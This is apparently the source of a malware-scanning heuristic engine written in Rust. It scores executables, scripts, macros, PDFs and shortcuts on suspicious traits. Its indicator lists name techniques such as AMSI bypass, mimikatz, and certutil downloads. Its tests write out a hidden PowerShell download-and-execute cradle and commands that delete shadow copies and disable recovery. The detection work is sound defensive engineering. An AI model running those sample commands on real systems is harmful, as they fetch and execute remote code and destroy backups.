//! Heuristic engine: scores files on suspicious traits so that new,
//! unknown malware can be detected without an exact signature.

use crate::pe;
use memchr::memmem;
use std::collections::HashSet;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FileKind {
    Pe,
    Zip,
    Ole,
    Pdf,
    Script,
    Lnk,
    Macro,
    Other,
}

pub const SCRIPT_EXTS: &[&str] = &[
    "ps1", "psm1", "psd1", "bat", "cmd", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "sh", "php", "py", "sct",
];
const EXEC_EXTS: &[&str] = &[
    "exe", "scr", "com", "pif", "bat", "cmd", "js", "jse", "vbs", "vbe", "wsf", "hta", "ps1", "lnk", "msi", "dll", "cpl",
];
const DOC_EXTS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "gif", "mp3", "mp4", "avi",
    "csv", "odt",
];

pub struct HeurResult {
    pub score: i32,
    pub reasons: Vec<String>,
    pub family: String,
}

#[derive(Default)]
struct Acc {
    items: Vec<(i32, String, &'static str)>,
}

impl Acc {
    fn add(&mut self, w: i32, reason: impl Into<String>, fam: &'static str) {
        self.items.push((w, reason.into(), fam));
    }

    fn finish(self) -> HeurResult {
        let score = self.items.iter().map(|i| i.0).sum::<i32>().max(0);
        let family = self
            .items
            .iter()
            .filter(|i| i.0 > 0)
            .max_by_key(|i| i.0)
            .map(|i| i.2.to_string())
            .unwrap_or_else(|| "Generic".into());
        let reasons = self
            .items
            .iter()
            .map(|(w, r, _)| format!("{r} ({}{w})", if *w >= 0 { "+" } else { "" }))
            .collect();
        HeurResult { score, reasons, family }
    }
}

pub fn base_name(name: &str) -> &str {
    name.rsplit(['\\', '/']).next().unwrap_or(name)
}

pub fn extension(name: &str) -> String {
    match base_name(name).rsplit_once('.') {
        Some((stem, e)) if !stem.is_empty() => e.trim().to_lowercase(),
        _ => String::new(),
    }
}

/// (malicious, suspicious) score thresholds.
pub fn thresholds(aggressive: bool) -> (i32, i32) {
    if aggressive {
        (50, 30)
    } else {
        (70, 45)
    }
}

fn contains(hay: &[u8], needle: &[u8]) -> bool {
    memmem::find(hay, needle).is_some()
}

fn utf16(s: &str) -> Vec<u8> {
    s.encode_utf16().flat_map(|c| c.to_le_bytes()).collect()
}

pub fn detect_kind(name: &str, data: &[u8]) -> FileKind {
    let ext = extension(name);
    if data.starts_with(b"MZ") {
        FileKind::Pe
    } else if data.starts_with(b"PK\x03\x04") {
        FileKind::Zip
    } else if data.starts_with(&[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]) {
        FileKind::Ole
    } else if contains(&data[..data.len().min(1024)], b"%PDF") {
        FileKind::Pdf
    } else if data.starts_with(&[0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0]) {
        FileKind::Lnk
    } else if base_name(name).eq_ignore_ascii_case("vbaproject.bin") {
        FileKind::Macro
    } else if SCRIPT_EXTS.contains(&ext.as_str()) {
        FileKind::Script
    } else {
        FileKind::Other
    }
}

pub fn analyze(name: &str, data: &[u8], kind: FileKind) -> HeurResult {
    let mut acc = Acc::default();
    name_checks(name, &mut acc);
    match kind {
        FileKind::Pe => pe_checks(name, data, &mut acc),
        FileKind::Script => script_checks(&extension(name), &decode_text(data), &mut acc),
        FileKind::Ole => macro_checks(data, false, &mut acc),
        FileKind::Macro => macro_checks(data, true, &mut acc),
        FileKind::Pdf => pdf_checks(data, &mut acc),
        FileKind::Lnk => lnk_checks(data, &mut acc),
        FileKind::Zip | FileKind::Other => {}
    }
    acc.finish()
}

/// Scores a command line (used for auto-start entries).
pub fn analyze_command_line(cmd: &str) -> HeurResult {
    let mut acc = Acc::default();
    script_checks("cmd", &cmd.to_lowercase(), &mut acc);
    acc.finish()
}

fn decode_text(data: &[u8]) -> String {
    let data = &data[..data.len().min(4 * 1024 * 1024)];
    if data.starts_with(&[0xFF, 0xFE]) {
        let u: Vec<u16> = data[2..].chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
        String::from_utf16_lossy(&u).to_lowercase()
    } else {
        String::from_utf8_lossy(data).to_lowercase()
    }
}

fn name_checks(name: &str, acc: &mut Acc) {
    let base = base_name(name).to_lowercase();
    if base.contains('\u{202E}') {
        acc.add(60, "Right-to-left override character hides the real extension", "Spoof");
    }
    let parts: Vec<&str> = base.split('.').collect();
    if parts.len() >= 3 {
        let last = parts[parts.len() - 1].trim();
        let prev = parts[parts.len() - 2].trim();
        if EXEC_EXTS.contains(&last) && DOC_EXTS.contains(&prev) {
            acc.add(45, format!("Double extension '.{prev}.{last}' disguises an executable"), "Spoof");
        }
    }
    if base.contains("     .") {
        acc.add(20, "Extension hidden behind padding spaces", "Spoof");
    }
}

fn pe_checks(name: &str, data: &[u8], acc: &mut Acc) {
    let ext = extension(name);
    if DOC_EXTS.contains(&ext.as_str()) {
        acc.add(60, format!("Windows executable disguised as .{ext} file"), "Spoof");
    }
    let Some(info) = pe::parse(data) else { return };

    const PACKERS: &[&str] = &[
        "upx0", "upx1", "upx2", ".aspack", ".adata", "mpress1", "mpress2", ".petite", ".nsp0", ".nsp1", ".themida",
        ".vmp0", ".vmp1", ".enigma1", "pec2",
    ];
    let mut high_entropy = false;
    let mut wx = false;
    for s in &info.sections {
        let lname = s.name.to_lowercase();
        if PACKERS.contains(&lname.as_str()) {
            acc.add(15, format!("Packer section '{}'", s.name), "Packed");
        }
        if s.entropy > 7.2 && s.raw_size > 4096 {
            high_entropy = true;
        }
        if s.is_exec() && s.is_write() {
            wx = true;
        }
    }
    if high_entropy {
        acc.add(20, "High-entropy section (packed or encrypted code)", "Packed");
    }
    if wx {
        acc.add(15, "Section is both writable and executable", "Packed");
    }
    if info.entry_point != 0 {
        match info.sections.iter().position(|s| s.contains_rva(info.entry_point)) {
            None => acc.add(15, "Entry point lies outside all sections", "Packed"),
            Some(i) if i == info.sections.len() - 1 && info.sections.len() > 2 => {
                acc.add(10, "Entry point in last section", "Packed")
            }
            _ => {}
        }
    }

    let names: HashSet<String> = info.imports.iter().map(|(_, f)| f.to_lowercase()).collect();
    let any = |l: &[&str]| l.iter().any(|n| names.contains(*n));
    if any(&["virtualallocex"])
        && any(&["writeprocessmemory"])
        && any(&["createremotethread", "ntcreatethreadex", "rtlcreateuserthread", "queueuserapc"])
    {
        acc.add(40, "Process injection API combination", "Injector");
    }
    if any(&["ntunmapviewofsection", "zwunmapviewofsection"])
        && any(&["setthreadcontext", "wow64setthreadcontext"])
        && any(&["resumethread"])
    {
        acc.add(40, "Process hollowing API combination", "Injector");
    }
    if any(&["setwindowshookexa", "setwindowshookexw"]) && any(&["getasynckeystate", "getkeystate", "getkeyboardstate"]) {
        acc.add(25, "Keyboard hooking (keylogger-like) APIs", "Spy");
    }
    if any(&["urldownloadtofilea", "urldownloadtofilew"]) {
        acc.add(15, "Downloads files from the Internet", "Downloader");
    }
    if any(&["isdebuggerpresent", "checkremotedebuggerpresent"]) {
        acc.add(5, "Anti-debugging checks", "Evasive");
    }
    if any(&["cryptencrypt", "bcryptencrypt"])
        && any(&["findfirstfilew", "findfirstfileexw"])
        && any(&["findnextfilew"])
        && any(&["getlogicaldrives", "getlogicaldrivestringsw"])
    {
        acc.add(25, "File encryption with drive enumeration (ransomware-like)", "Ransom");
    }
    if any(&["minidumpwritedump"]) && any(&["openprocess"]) && any(&["adjusttokenprivileges"]) {
        acc.add(35, "Dumps process memory with elevated privileges (credential theft)", "PSW");
    }
    if any(&["credenumeratea", "credenumeratew", "lsaretrieveprivatedata"]) {
        acc.add(10, "Reads stored credentials", "PSW");
    }
    if !info.is_dll {
        if info.imports.is_empty() {
            acc.add(15, "No import table", "Packed");
        } else if info.imports.len() <= 6 && any(&["loadlibrarya", "loadlibraryw"]) && any(&["getprocaddress"]) {
            acc.add(20, "Minimal imports with dynamic API resolution", "Packed");
        }
    }
    let now = chrono::Utc::now().timestamp() as u64;
    if info.timestamp as u64 > now + 86_400 && info.timestamp != u32::MAX {
        acc.add(5, "Compile timestamp in the future", "Generic");
    }
    if info.overlay > 1024 * 1024 && info.overlay * 10 > data.len() * 6 {
        acc.add(5, "Large appended overlay data", "Dropper");
    }
    if info.has_signature {
        acc.add(-25, "Has an embedded Authenticode signature", "Generic");
    }
}

type ScriptIndicator = (&'static [&'static str], i32, &'static str, &'static str);

const SCRIPT_IND: &[ScriptIndicator] = &[
    (&["frombase64string"], 15, "Decodes a Base64 payload", "Obfuscated"),
    (&["-encodedcommand", " -enc ", " -ec "], 20, "Runs an encoded PowerShell command", "Obfuscated"),
    (&["invoke-expression", "iex(", "iex (", "| iex", "|iex"], 15, "Executes dynamically built code", "Dropper"),
    (
        &["downloadstring", "downloadfile", "downloaddata", "invoke-webrequest", "net.webclient", "start-bitstransfer", "msxml2.xmlhttp", "winhttp.winhttprequest"],
        15,
        "Downloads content from the Internet",
        "Downloader",
    ),
    (&["-windowstyle hidden", "-w hidden", "-win hidden"], 15, "Hides its window", "Dropper"),
    (&["-executionpolicy bypass", "-ep bypass", "-exec bypass"], 10, "Bypasses PowerShell execution policy", "Dropper"),
    (&["delete shadows", "shadowcopy delete", "resize shadowstorage"], 50, "Deletes Volume Shadow Copies", "Ransom"),
    (&["recoveryenabled no", "bootstatuspolicy ignoreallfailures"], 40, "Disables Windows recovery", "Ransom"),
    (&["wbadmin delete catalog"], 40, "Deletes the backup catalog", "Ransom"),
    (&["certutil -decode", "certutil -urlcache", "certutil.exe -urlcache", "certutil -f -urlcache"], 30, "Abuses certutil to download or decode", "Downloader"),
    (&["bitsadmin /transfer"], 20, "Abuses BITS to download", "Downloader"),
    (&["set-mppreference", "add-mppreference -exclusion", "disablerealtimemonitoring"], 45, "Tampers with antivirus settings", "Evasive"),
    (&["amsiutils", "amsiinitfailed", "amsiscanbuffer"], 50, "AMSI bypass attempt", "Evasive"),
    (&["\\currentversion\\run"], 20, "Writes an auto-start registry key", "Persistence"),
    (&["schtasks /create", "register-scheduledtask"], 10, "Creates a scheduled task", "Persistence"),
    (&["virtualalloc", "interopservices.marshal]::copy"], 20, "In-memory shellcode loader pattern", "Injector"),
    (&["wscript.shell", "shell.application"], 10, "Uses Windows shell automation", "Dropper"),
    (&["sekurlsa", "invoke-mimikatz"], 50, "Credential dumping tool", "PSW"),
    (&["advfirewall set allprofiles state off", "firewall set opmode disable"], 30, "Disables Windows Firewall", "Evasive"),
    (&["clear-eventlog", "wevtutil cl"], 25, "Clears event logs", "Evasive"),
];

fn script_checks(ext: &str, text: &str, acc: &mut Acc) {
    for (needles, w, reason, fam) in SCRIPT_IND {
        if needles.iter().any(|n| text.contains(n)) {
            acc.add(*w, *reason, fam);
        }
    }
    if text.contains("net localgroup administrators") && text.contains("/add") {
        acc.add(20, "Adds a user to the Administrators group", "Backdoor");
    }
    // Long Base64 blobs
    let mut run = 0usize;
    let mut longest = 0usize;
    for b in text.bytes() {
        if b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=' {
            run += 1;
            longest = longest.max(run);
        } else {
            run = 0;
        }
    }
    if longest >= 1000 {
        acc.add(15, "Large encoded data blob", "Obfuscated");
    }
    if (ext == "bat" || ext == "cmd") && text.matches('^').count() > 50 {
        acc.add(20, "Caret-character obfuscation", "Obfuscated");
    }
    let charcodes = text.matches("chr(").count() + text.matches("char(").count() + text.matches("[char]").count();
    if charcodes > 40 {
        acc.add(20, "Character-code string obfuscation", "Obfuscated");
    }
}

fn macro_checks(data: &[u8], is_vba_container: bool, acc: &mut Acc) {
    let has_vba = is_vba_container
        || contains(data, b"Attribute VB_")
        || contains(data, &utf16("_VBA_PROJECT"))
        || contains(data, b"VBA_PROJECT");
    if !has_vba {
        return;
    }
    acc.add(20, "Contains VBA macros", "Macro");
    let lower = data.to_ascii_lowercase();
    const AUTO: &[&str] = &["autoopen", "auto_open", "document_open", "workbook_open", "autoexec", "document_new", "auto_close"];
    if AUTO.iter().any(|k| contains(&lower, k.as_bytes())) {
        acc.add(30, "Macro runs automatically when the document opens", "Macro");
    }
    const SUS: &[&str] = &[
        "shell", "createobject", "wscript", "urldownloadtofile", "powershell", "xmlhttp", "adodb.stream", "callbyname",
        "environ(",
    ];
    let mut extra = 0;
    for k in SUS {
        if extra < 40 && contains(&lower, k.as_bytes()) {
            acc.add(8, format!("Macro uses '{k}'"), "Macro");
            extra += 8;
        }
    }
}

fn pdf_checks(data: &[u8], acc: &mut Acc) {
    if contains(data, b"/JavaScript") || contains(data, b"/JS") {
        acc.add(15, "PDF contains JavaScript", "PDF");
    }
    if contains(data, b"/OpenAction") || contains(data, b"/AA") {
        acc.add(10, "PDF has automatic actions", "PDF");
    }
    if contains(data, b"/Launch") {
        acc.add(30, "PDF can launch external programs", "PDF");
    }
    if contains(data, b"/EmbeddedFile") {
        acc.add(10, "PDF has embedded files", "PDF");
    }
}

fn lnk_checks(data: &[u8], acc: &mut Acc) {
    let text: Vec<u8> = data.iter().copied().filter(|b| *b != 0).collect();
    let text = String::from_utf8_lossy(&text).to_lowercase();
    let launcher = ["powershell", "mshta", "cmd.exe", "wscript", "cscript", "rundll32", "regsvr32"]
        .iter()
        .any(|k| text.contains(k));
    let payload = ["http", "-enc", "frombase64", "downloadstring", "javascript:"].iter().any(|k| text.contains(k));
    if launcher && payload {
        acc.add(55, "Shortcut launches a script interpreter with a remote/encoded payload", "Dropper");
    } else if launcher && text.contains("hidden") {
        acc.add(30, "Shortcut launches a hidden script interpreter", "Dropper");
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn double_extension() {
        let r = analyze("invoice.pdf.exe", b"MZ", FileKind::Pe);
        assert!(r.score >= 45, "{:?}", r.reasons);
        assert_eq!(r.family, "Spoof");
    }

    #[test]
    fn malicious_powershell() {
        let s = b"powershell -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"";
        let r = analyze("run.ps1", s, FileKind::Script);
        let (_, med) = thresholds(false);
        assert!(r.score >= med, "score {} {:?}", r.score, r.reasons);
    }

    #[test]
    fn ransomware_script() {
        let s = b"vssadmin delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled no";
        let r = analyze("x.bat", s, FileKind::Script);
        assert!(r.score >= thresholds(false).0);
        assert_eq!(r.family, "Ransom");
    }

    #[test]
    fn benign_script_is_clean() {
        let r = analyze("hello.ps1", b"Write-Host 'Hello world'\nGet-ChildItem C:\\Users", FileKind::Script);
        assert_eq!(r.score, 0);
    }
}
